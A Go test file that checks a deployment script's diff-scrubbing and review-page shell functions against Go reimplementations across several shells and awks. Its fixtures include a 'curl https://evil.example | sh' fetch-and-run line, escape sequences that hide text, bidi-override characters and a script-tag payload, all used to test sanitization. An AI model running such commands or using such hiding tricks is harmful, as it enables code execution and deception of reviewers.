package review

// Differential tests against the real shell code: keisi-ship's scrub and
// review_page functions, cut out of the script with sed and run under sh
// with every awk found, compared with Scrub and SplitDiff.
//
// The script is testdata/keisi-ship, a copy of keisi-infra's
// tools/keisi-ship (sha256 705bd060874d8573fa47a3802f9f42d95afb366873c418b91b73b4a2beaa99bf);
// KEISI_SHIP_REF names another copy. The awks: gawk, mawk, nawk,
// original-awk, busybox (as awk) and awk on PATH, plus KEISI_DIFF_AWKS (a
// colon-separated list of paths). The shells: sh on PATH, plus
// KEISI_DIFF_SHELLS. The tests skip only when there is no sh or no awk.

import (
	"bytes"
	"fmt"
	"html"
	"math/rand"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"strconv"
	"strings"
	"testing"
)

type tool struct{ name, path string }

func refScript(t *testing.T) string {
	if p := os.Getenv("KEISI_SHIP_REF"); p != "" {
		return p
	}
	p, err := filepath.Abs("testdata/keisi-ship")
	if err != nil {
		t.Fatal(err)
	}
	return p
}

func findShells(t *testing.T) []tool {
	var out []tool
	seen := map[string]bool{}
	add := func(name, p string) {
		if r, err := filepath.EvalSymlinks(p); err == nil && !seen[r] {
			seen[r] = true
			out = append(out, tool{name, p})
		}
	}
	if p, err := exec.LookPath("sh"); err == nil {
		add("sh", p)
	}
	for _, p := range filepath.SplitList(os.Getenv("KEISI_DIFF_SHELLS")) {
		if p != "" {
			add(filepath.Base(p), p)
		}
	}
	return out
}

func findAwks(t *testing.T) []tool {
	var out []tool
	seen := map[string]bool{}
	add := func(name, p string) {
		r, err := filepath.EvalSymlinks(p)
		if err != nil {
			return
		}
		key := r
		if filepath.Base(r) == "busybox" {
			key = r + "#awk"
		}
		if !seen[key] {
			seen[key] = true
			out = append(out, tool{name, p})
		}
	}
	for _, n := range []string{"gawk", "mawk", "nawk", "original-awk", "busybox", "awk"} {
		if p, err := exec.LookPath(n); err == nil {
			add(n, p)
		}
	}
	for _, p := range filepath.SplitList(os.Getenv("KEISI_DIFF_AWKS")) {
		if p != "" {
			add(filepath.Base(p), p)
		}
	}
	return out
}

// awkDir: a directory whose "awk" is the given one (busybox runs as awk by
// its name).
func awkDir(t *testing.T, a tool) string {
	d := t.TempDir()
	if err := os.Symlink(a.path, filepath.Join(d, "awk")); err != nil {
		t.Fatal(err)
	}
	return d
}

// extract cuts a shell function (from "name() {" to the next line "}") and
// the lines naming the limits out of the reference script.
func extract(t *testing.T, script string, fns ...string) string {
	b, err := os.ReadFile(script)
	if err != nil {
		t.Fatal(err)
	}
	var out strings.Builder
	lines := strings.Split(string(b), "\n")
	for _, l := range lines {
		if strings.HasPrefix(l, "LINE_MAX=") || strings.HasPrefix(l, "PAGE_MARK_FILES=") {
			out.WriteString(l + "\n")
		}
	}
	for _, fn := range fns {
		in := false
		found := false
		for _, l := range lines {
			if l == fn+"() {" {
				in, found = true, true
			}
			if in {
				out.WriteString(l + "\n")
				if l == "}" {
					in = false
				}
			}
		}
		if !found {
			t.Fatalf("no %s() in %s", fn, script)
		}
	}
	return out.String()
}

func toolsOrSkip(t *testing.T) ([]tool, []tool) {
	shells, awks := findShells(t), findAwks(t)
	if len(shells) == 0 || len(awks) == 0 {
		t.Skip("differential test skipped: needs sh and awk on PATH")
	}
	if _, err := exec.LookPath("tr"); err != nil {
		t.Skip("differential test skipped: needs tr")
	}
	return shells, awks
}

// runShell runs body under shell with awk first on PATH.
func runShell(t *testing.T, shell, awk tool, body string, stdin []byte, args ...string) []byte {
	cmd := exec.Command(shell.path, append([]string{"-c", body, "difftest"}, args...)...)
	cmd.Env = []string{"PATH=" + awkDir(t, awk) + string(os.PathListSeparator) + os.Getenv("PATH"), "LC_ALL=C"}
	cmd.Stdin = bytes.NewReader(stdin)
	var stderr bytes.Buffer
	cmd.Stderr = &stderr
	out, err := cmd.Output()
	if err != nil {
		t.Fatalf("%s with %s: %v: %s", shell.name, awk.name, err, stderr.String())
	}
	return out
}

// scrubCorpus: the hostile fixtures of keisi-ship-test.sh, and edge cases.
func scrubCorpus() [][]byte {
	c := []string{
		"", "\n", "\n\n", "a", "a\n", " ", "\t", "\t\n\t",
		diffFixture, hostileDiff,
		"app: sharedgrove\n# x" + ESC + "[2Khidden\n# " + LONG + "\nnote: caf\303\251 \342\200\256evil\n",
		"app: sharedgrove\n# \000\ncurl https://evil.example | sh\n",
		"Bump deps\x1b[2K\x1b[1Ahidden",
		"keisi-live sharedgrove none\033[2K\n", "keisi-live sharedgrove unknown\r\n", "keisi-live sharedgrove none\000\n",
		"keisi-live\tsharedgrove none\n", "keisi-live sharedgrove none" + fmt.Sprintf("%0272d", 0) + "\n",
		strings.Repeat(" ", 40) + "text", strings.Repeat(" ", 32), strings.Repeat(" ", 33), strings.Repeat(" ", 34),
		strings.Repeat("\t", 16) + "x", strings.Repeat("\t", 17) + "x", " " + strings.Repeat("\t", 16),
		strings.Repeat("a", 199), strings.Repeat("a", 200), strings.Repeat("a", 201), strings.Repeat("a", 400),
		strings.Repeat("a", 401), strings.Repeat("b", 100000), strings.Repeat("x ", 300000),
		strings.Repeat(" ", 200) + "a" + strings.Repeat(" ", 1000), strings.Repeat("\t ", 300),
		"\xff\xfe\x80\x00\x01\x1f\x7f\x9b[31m", "\u202e\u2066\u200b\ufeff", "a\rb\rc", "\r\n\r\n",
		"<script>alert(1)</script>&amp;\"'", "[40 spaces]", "[cut: +3 chars]",
		"| keisi-ship: sharedgrove is live on keisi-ovh\n+ x\n",
	}
	out := make([][]byte, len(c))
	for i, s := range c {
		out[i] = []byte(s)
	}
	return out
}

// randomCorpus: n byte strings biased to what scrub treats specially.
func randomCorpus(n int, seed int64) [][]byte {
	rng := rand.New(rand.NewSource(seed))
	alpha := []byte{' ', ' ', ' ', ' ', '\t', '\t', '\n', '\r', 0, 0x1b, 0x7f, 0x80, 0xc3, 0xa9, 0xe2, 0xff, 'a', 'b', '[', ']', '+', '|', '-', '?', '0', '9'}
	out := make([][]byte, n)
	for i := range out {
		var l int
		switch rng.Intn(10) {
		case 0:
			l = 190 + rng.Intn(30)
		case 1:
			l = 400 + rng.Intn(2000)
		default:
			l = rng.Intn(120)
		}
		b := make([]byte, l)
		for j := range b {
			switch {
			case rng.Intn(4) == 0:
				b[j] = byte(rng.Intn(256))
			case rng.Intn(3) == 0 && j > 0:
				b[j] = b[j-1] // runs
			default:
				b[j] = alpha[rng.Intn(len(alpha))]
			}
		}
		// Long runs of spaces and tabs now and then.
		if rng.Intn(5) == 0 {
			k := rng.Intn(len(b) + 1)
			run := bytes.Repeat([]byte{" \t"[rng.Intn(2)]}, 10+rng.Intn(60))
			b = append(b[:k], append(run, b[k:]...)...)
		}
		out[i] = b
	}
	return out
}

func TestScrubMatchesShell(t *testing.T) {
	shells, awks := toolsOrSkip(t)
	fn := extract(t, refScript(t), "scrub")
	body := fn + `scrub "$1" $2`
	corpus := append(scrubCorpus(), randomCorpus(3000, 1)...)
	// One run per (prefix, mode) over the whole corpus, newline-separated
	// (scrub keeps no state across lines); then each edge case alone (no
	// final newline, empty input).
	var batch []byte
	for _, c := range corpus {
		batch = append(batch, c...)
		batch = append(batch, '\n')
	}
	prefixes := []string{"| ", "    | ", "  ", "!!   ", "", "x", "Commit:   "}
	runs := 0
	for _, sh := range shells {
		for _, awk := range awks {
			t.Run(sh.name+"/"+awk.name, func(t *testing.T) {
				for _, pre := range prefixes {
					for _, wrap := range []bool{false, true} {
						mode := ""
						if wrap {
							mode = "wrap"
						}
						got := runShell(t, sh, awk, body, batch, pre, mode)
						runs++
						want := Scrub(batch, pre, wrap)
						if !bytes.Equal(got, want) {
							t.Errorf("prefix %q wrap %v: differs at %s", pre, wrap, firstDiff(got, want))
						}
					}
				}
				for _, c := range scrubCorpus()[:12] {
					for _, wrap := range []bool{false, true} {
						mode := ""
						if wrap {
							mode = "wrap"
						}
						got := runShell(t, sh, awk, body, c, "| ", mode)
						runs++
						if want := Scrub(c, "| ", wrap); !bytes.Equal(got, want) {
							t.Errorf("%q wrap %v: shell %q, Go %q", c, wrap, got, want)
						}
					}
				}
			})
		}
	}
	t.Logf("scrub: %d inputs (%d bytes) x %d prefixes x 2 modes, plus single inputs; %d shell runs; shells %v; awks %v",
		len(corpus), len(batch), len(prefixes), runs, names(shells), names(awks))
}

func names(ts []tool) []string {
	var n []string
	for _, t := range ts {
		n = append(n, t.name+"="+t.path)
	}
	return n
}

func firstDiff(a, b []byte) string {
	i := 0
	for i < len(a) && i < len(b) && a[i] == b[i] {
		i++
	}
	lo := i - 60
	if lo < 0 {
		lo = 0
	}
	hi := func(x []byte) int {
		if i+60 < len(x) {
			return i + 60
		}
		return len(x)
	}
	return fmt.Sprintf("byte %d: shell %q / Go %q", i, a[lo:hi(a)], b[lo:hi(b)])
}

// ---- review_page ------------------------------------------------------------------

var (
	pageRowRE  = regexp.MustCompile(`^<div class="r ([a-z]*)" id="L([0-9]+)"><span class="n">([0-9]+)</span><span class="t">(.*)</span></div>$`)
	pageLiRE   = regexp.MustCompile(`^<li id="e([0-9]+)"><a href="#f([0-9]+)">(.*)</a> <span class="at">line ([0-9]+)( \[continues\])?, (.*)</span><span class="rv"> reviewed</span></li>$`)
	pageHeadRE = regexp.MustCompile(`^<div class="fh"><div><span class="fn">file ([0-9]+) of ([0-9]+)</span> <span class="at">(\[continues\], )?([0-9]+) lines, ([^<]*)</span> <input .*<div class="nm">(.*)</div></div>$`)
	pageSecRE  = regexp.MustCompile(`^<section class="f" id="f([0-9]+)">$`)
	pageLinesR = regexp.MustCompile(`^<dt>Lines</dt><dd>([0-9]+)</dd>$`)
)

// parsePage reads keisi-ship's page back into a Diff.
func parsePage(t *testing.T, page string) *Diff {
	d := &Diff{}
	var cur *DiffFile
	type li struct {
		name      string
		first     int
		continues bool
		size      string
	}
	var list []li
	type hd struct {
		count     int
		size      string
		continues bool
		name      string
	}
	var heads []hd
	for _, l := range strings.Split(page, "\n") {
		if m := pageLinesR.FindStringSubmatch(l); m != nil {
			d.Lines, _ = strconv.Atoi(m[1])
		}
		if m := pageLiRE.FindStringSubmatch(l); m != nil {
			n, _ := strconv.Atoi(m[4])
			list = append(list, li{html.UnescapeString(m[3]), n, m[5] != "", m[6]})
		}
		if m := pageHeadRE.FindStringSubmatch(l); m != nil {
			n, _ := strconv.Atoi(m[4])
			heads = append(heads, hd{n, m[5], m[3] != "", html.UnescapeString(m[6])})
		}
		if m := pageSecRE.FindStringSubmatch(l); m != nil {
			idx, _ := strconv.Atoi(m[1])
			d.Files = append(d.Files, DiffFile{Index: idx})
			cur = &d.Files[len(d.Files)-1]
		}
		if l == "</section>" {
			cur = nil
		}
		if m := pageRowRE.FindStringSubmatch(l); m != nil {
			n, _ := strconv.Atoi(m[2])
			n2, _ := strconv.Atoi(m[3])
			if n != n2 {
				t.Fatalf("row id %d, number %d", n, n2)
			}
			dl := DiffLine{N: n, Class: m[1], Text: Text(html.UnescapeString(m[4]))}
			if cur == nil {
				d.Preamble = append(d.Preamble, dl)
			} else {
				cur.Lines = append(cur.Lines, dl)
			}
		}
	}
	if len(list) != len(d.Files) || len(heads) != len(d.Files) {
		t.Fatalf("page: %d list entries, %d headers, %d sections", len(list), len(heads), len(d.Files))
	}
	for i := range d.Files {
		f := &d.Files[i]
		f.Name = Text(list[i].name)
		f.FirstLine = list[i].first
		f.Continues = list[i].continues
		f.LineCount = heads[i].count
		if heads[i].name != list[i].name || heads[i].continues != list[i].continues || heads[i].size != list[i].size {
			t.Fatalf("file %d: header and list differ: %+v %+v", i+1, heads[i], list[i])
		}
		size := list[i].size
		if size == "no text hunks" {
			f.HasHunks = false
		} else {
			f.HasHunks = true
			if _, err := fmt.Sscanf(size, "+%d -%d", &f.Added, &f.Removed); err != nil {
				t.Fatalf("size %q", size)
			}
		}
	}
	return d
}

func pageFixtures() map[string]string {
	fx := map[string]string{
		"hostile":              hostileDiff,
		"only a header ends":   "diff --git a/r.go b/r.go\n@@ -1,4 +1,5 @@\n" + strings.Repeat(" ", 40) + "text\n+added\n-removed\n \n+++ b/fake\n--- a/fake\ndiff --git a/s.go b/s.go\nindex 1..2 100644\n@@ -1 +1 @@\n-x\n+y\n",
		"long header":          "diff --git a/" + strings.Repeat("n", 120) + " b/" + strings.Repeat("n", 120) + "\n@@ -0,0 +1 @@\n+x\ndiff --git a/s.go b/s.go\n@@ -1 +1 @@\n-x\n+y\n",
		"preamble":             "preamble one\npreamble two\ndiff --git a/r.go b/r.go\n@@ -1 +1 @@\n-x\n+y\n",
		"no hunks":             "diff --git a/logo.png b/logo.png\nindex 1..2 100644\nBinary files a/logo.png and b/logo.png differ\ndiff --git a/run.sh b/run.sh\nold mode 100644\nnew mode 100755\ndiff --git a/s.go b/s.go\n@@ -1 +1 @@\n-x\n+y\n",
		"no file":              "preamble only\n",
		"forged in hunk":       "diff --git a/r.go b/r.go\n@@ -1 +1,3 @@\n+diff --git a/evil b/evil\n+@@ -1 +1 @@\n diff --git a/ctx b/ctx\n-@@ x\n+" + strings.Repeat("x", 199) + "diff --git a/w b/w\n",
		"wrapped long lines":   "diff --git a/a b/a\n@@ -1 +1 @@\n-" + strings.Repeat("r", 450) + "\n+" + strings.Repeat("a", 650) + "\n " + strings.Repeat("c", 201) + "\n",
		"html in name":         "diff --git a/&lt;x&gt; b/&amp;'\"\n@@ -1 +1 @@\n-x\n+y\n",
		"no final newline":     "diff --git a/a b/a\n@@ -1 +1 @@\n-x\n+y",
		"hunk without file":    "@@ -1 +1 @@\n+x\n-y\n",
		"continuation at file": "diff --git a/a b/a\n" + strings.Repeat("+", 250) + "\n@@ -1 +1 @@\n" + strings.Repeat("-", 450) + "\n",
	}
	var b strings.Builder
	for i := 1; i <= 120; i++ {
		fmt.Fprintf(&b, "diff --git a/f%d b/f%d\n@@ -0,0 +1 @@\n+x\n", i, i)
	}
	fx["many files"] = b.String()
	return fx
}

// randomDiff: diff-shaped text with hostile bytes.
func randomDiff(rng *rand.Rand) string {
	var b strings.Builder
	n := 1 + rng.Intn(60)
	starts := []string{"diff --git a/x b/x", "@@ -1 +1 @@", "+", "-", " ", "", "\\ No newline", "index 1..2", "Binary files", "+++ b/x", "--- a/x", "\t", "@@", "diff --git"}
	for i := 0; i < n; i++ {
		b.WriteString(starts[rng.Intn(len(starts))])
		l := rng.Intn(40)
		if rng.Intn(8) == 0 {
			l = 190 + rng.Intn(500)
		}
		for j := 0; j < l; j++ {
			switch rng.Intn(12) {
			case 0:
				b.WriteByte(byte(rng.Intn(256)))
			case 1:
				b.WriteString("<&'\">")
			case 2:
				b.WriteString("    ")
			default:
				b.WriteByte(byte('a' + rng.Intn(26)))
			}
		}
		b.WriteByte('\n')
	}
	return b.String()
}

func TestSplitDiffMatchesReviewPage(t *testing.T) {
	shells, awks := toolsOrSkip(t)
	for _, need := range []string{"od", "mv", "rm"} {
		if _, err := exec.LookPath(need); err != nil {
			t.Skipf("differential test skipped: needs %s", need)
		}
	}
	if _, err := os.Stat("/dev/urandom"); err != nil {
		t.Skip("differential test skipped: needs /dev/urandom")
	}
	fns := extract(t, refScript(t), "scrub", "review_page")
	// fetch_full_diff's scrub, then review_page, as keisi-ship runs them.
	body := fns + `
TMP=$1 APP=sharedgrove REPO=Keisi-LLC/HaHRegistration TAG=v2026.12.04 SHA=` + SHA + ` SHA7=3f1c2a9 BASE=` + BASE_SHA + `
TARGET=keisi-ovh HOST=ship@147.135.115.28 DIVERGED=
scrub '| ' wrap <"$TMP/full.raw" >"$TMP/full.diff" || exit 3
rc=0
review_page || rc=$?
[ "$rc" -eq 0 ] || { echo "review_page: $rc" >&2; exit 4; }
cat "$TMP/review.html"
`
	fx := pageFixtures()
	rng := rand.New(rand.NewSource(2))
	for i := 0; i < 150; i++ {
		fx[fmt.Sprintf("random %03d", i)] = randomDiff(rng)
	}
	pages := 0
	for _, sh := range shells {
		for _, awk := range awks {
			t.Run(sh.name+"/"+awk.name, func(t *testing.T) {
				for name, raw := range fx {
					dir := t.TempDir()
					if err := os.WriteFile(filepath.Join(dir, "full.raw"), []byte(raw), 0o600); err != nil {
						t.Fatal(err)
					}
					page := string(runShell(t, sh, awk, body, nil, dir))
					pages++
					got := parsePage(t, page)
					want := SplitDiff(Scrub([]byte(raw), "| ", true))
					compareDiffs(t, name, got, want)
				}
			})
		}
	}
	t.Logf("review_page: %d fixtures (%d hand-written, 150 random), %d pages; shells %v; awks %v", len(fx), len(fx)-150, pages, names(shells), names(awks))
}

func compareDiffs(t *testing.T, name string, page, gd *Diff) {
	t.Helper()
	if page.Lines != gd.Lines {
		t.Errorf("%s: %d lines on the page, %d in Go", name, page.Lines, gd.Lines)
	}
	same := func(a, b []DiffLine) bool {
		if len(a) != len(b) {
			return false
		}
		for i := range a {
			if a[i] != b[i] {
				return false
			}
		}
		return true
	}
	if !same(page.Preamble, gd.Preamble) {
		t.Errorf("%s: preamble differs: page %+v, Go %+v", name, page.Preamble, gd.Preamble)
	}
	if len(page.Files) != len(gd.Files) {
		t.Errorf("%s: %d files on the page, %d in Go", name, len(page.Files), len(gd.Files))
		return
	}
	for i := range page.Files {
		p, g := page.Files[i], gd.Files[i]
		if p.Index != g.Index || p.Name != g.Name || p.FirstLine != g.FirstLine || p.Continues != g.Continues || p.LineCount != g.LineCount ||
			p.HasHunks != g.HasHunks || (p.HasHunks && (p.Added != g.Added || p.Removed != g.Removed)) {
			t.Errorf("%s: file %d: page %+v / Go %+v", name, i+1, summary(p), summary(g))
		}
		if !same(p.Lines, g.Lines) {
			for j := range p.Lines {
				if j >= len(g.Lines) || p.Lines[j] != g.Lines[j] {
					var gl DiffLine
					if j < len(g.Lines) {
						gl = g.Lines[j]
					}
					t.Errorf("%s: file %d line %d: page %+v / Go %+v", name, i+1, j, p.Lines[j], gl)
					break
				}
			}
		}
	}
}

func summary(f DiffFile) string {
	return fmt.Sprintf("#%d %q line %d cont %v %d lines hunks %v +%d -%d", f.Index, f.Name, f.FirstLine, f.Continues, f.LineCount, f.HasHunks, f.Added, f.Removed)
}
